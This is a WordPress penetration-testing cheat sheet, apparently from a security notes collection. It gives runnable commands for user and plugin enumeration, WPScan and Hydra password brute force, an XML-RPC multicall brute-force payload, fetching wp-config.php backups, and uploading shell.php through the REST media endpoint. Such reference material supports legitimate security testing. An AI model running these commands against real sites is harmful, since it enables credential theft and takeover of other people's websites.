# 🌐 WordPress Penetration Testing

## Overview

WordPress powers ~43% of the web. Its plugin/theme ecosystem creates a massive attack surface. Always confirm authorization before testing.

---

## Information Gathering

### Version Detection

```bash
# Banner grabbing
curl -s http://target.com/ | grep 'content="WordPress'
curl -s http://target.com/readme.html | head -20
curl -s http://target.com/feed/ | grep '<generator>'

# Login page reveals version in some themes
curl -s http://target.com/wp-login.php | grep 'ver='
```

### User Enumeration

```bash
# Author archives (ID-based enum)
curl http://target.com/?author=1
curl http://target.com/?author=2

# XML-RPC
curl http://target.com/xmlrpc.php

# WP REST API
curl http://target.com/wp-json/wp/v2/users
curl http://target.com/?rest_route=/wp/v2/users

# WPScan user enum
wpscan --url http://target.com/ --enumerate u
```

### Plugin & Theme Discovery

```bash
# WPScan – Full passive scan
wpscan --url http://target.com/ --enumerate p,t,vp,vt

# Manual detection
curl -s http://target.com/ | grep 'wp-content/plugins'
curl -s http://target.com/ | grep 'wp-content/themes'

# Check if plugin exists
curl -I http://target.com/wp-content/plugins/PLUGIN_NAME/readme.txt
```

---

## WPScan Usage

```bash
# Basic scan
wpscan --url http://target.com/

# Full vulnerability scan (requires API token)
wpscan --url http://target.com/ --api-token YOUR_TOKEN --enumerate vp,vt,u

# Aggressive mode
wpscan --url http://target.com/ --detection-mode aggressive

# Enumerate everything
wpscan --url http://target.com/ --enumerate p,t,u,m,cb,dbe --api-token TOKEN

# Brute-force login
wpscan --url http://target.com/ -U users.txt -P /usr/share/wordlists/rockyou.txt

# With proxy
wpscan --url http://target.com/ --proxy http://127.0.0.1:8080
```

---

## XML-RPC Attacks

```bash
# Check if XML-RPC is enabled
curl -s -X POST http://target.com/xmlrpc.php -d '
<methodCall>
  <methodName>system.listMethods</methodName>
  <params></params>
</methodCall>'

# Brute-force via XML-RPC (multicall – 100 passwords per request)
curl -s -X POST http://target.com/xmlrpc.php -d '
<methodCall>
  <methodName>system.multicall</methodName>
  <params><param><value><array><data>
    <value><struct>
      <member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>
      <member><name>params</name><value><array><data>
        <value><string>admin</string></value>
        <value><string>password123</string></value>
      </data></array></value></member>
    </struct></value>
  </data></array></value></param></params>
</methodCall>'
```

---

## Common Vulnerabilities

### Unauthenticated File Upload

Many WordPress plugins have unrestricted file upload vulnerabilities:

```bash
# Find vulnerable plugins via WPScan
wpscan --url http://target.com/ --enumerate vp --api-token TOKEN

# Common CVEs
# CVE-2021-24145 – Modern Events Calendar Lite: MIME unrestricted upload
# CVE-2021-25003 – WPCargo < 6.9.0: Authenticated RCE
# CVE-2024-2194  – WP Statistics: SQLi
```

### wp-config.php Exposure

```bash
# Sometimes accessible on misconfigured servers
curl http://target.com/wp-config.php
curl http://target.com/wp-config.php.bak
curl http://target.com/wp-config.old
curl http://target.com/backup/wp-config.php.bak
```

### Debug Log

```
http://target.com/wp-content/debug.log
```

### Exposed readme.txt

```
http://target.com/readme.html
http://target.com/readme.txt
```

---

## Login Brute Force (wp-login.php)

```bash
# Hydra
hydra -L users.txt -P passwords.txt target.com http-post-form '/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In:Invalid username'

# WPScan (recommended)
wpscan --url http://target.com/ -U admin -P rockyou.txt
```

---

## REST API Vulnerabilities

```bash
# User enumeration
curl http://target.com/wp-json/wp/v2/users

# Create post if authenticated
curl -X POST http://target.com/wp-json/wp/v2/posts \
  -u "admin:password" \
  -H "Content-Type: application/json" \
  -d '{"title":"test","content":"test","status":"publish"}'

# Media upload (may allow RCE if misconfigured)
curl -X POST http://target.com/wp-json/wp/v2/media \
  -u "author:password" \
  -H "Content-Disposition: attachment; filename=shell.php" \
  --data-binary @shell.php
```

---

## Checklist

- [ ] Identify WordPress version
- [ ] Enumerate users via REST API / author archives
- [ ] Enumerate plugins and themes
- [ ] Run WPScan with API token for known CVEs
- [ ] Check XML-RPC availability
- [ ] Check for exposed `debug.log`, `readme.html`, `wp-config.php.bak`
- [ ] Check REST API endpoints
- [ ] Test login page for brute-force protection
- [ ] Look for default admin credentials
- [ ] Test file upload in media library (if authenticated)

---

## References

- [WPScan](https://wpscan.com/)
- [WPVulnDB](https://wpscan.com/vulnerability-list)
- [HackTricks - WordPress](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/wordpress)
- [PayloadsAllTheThings - WordPress](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Wordpres%20pentesting.md)
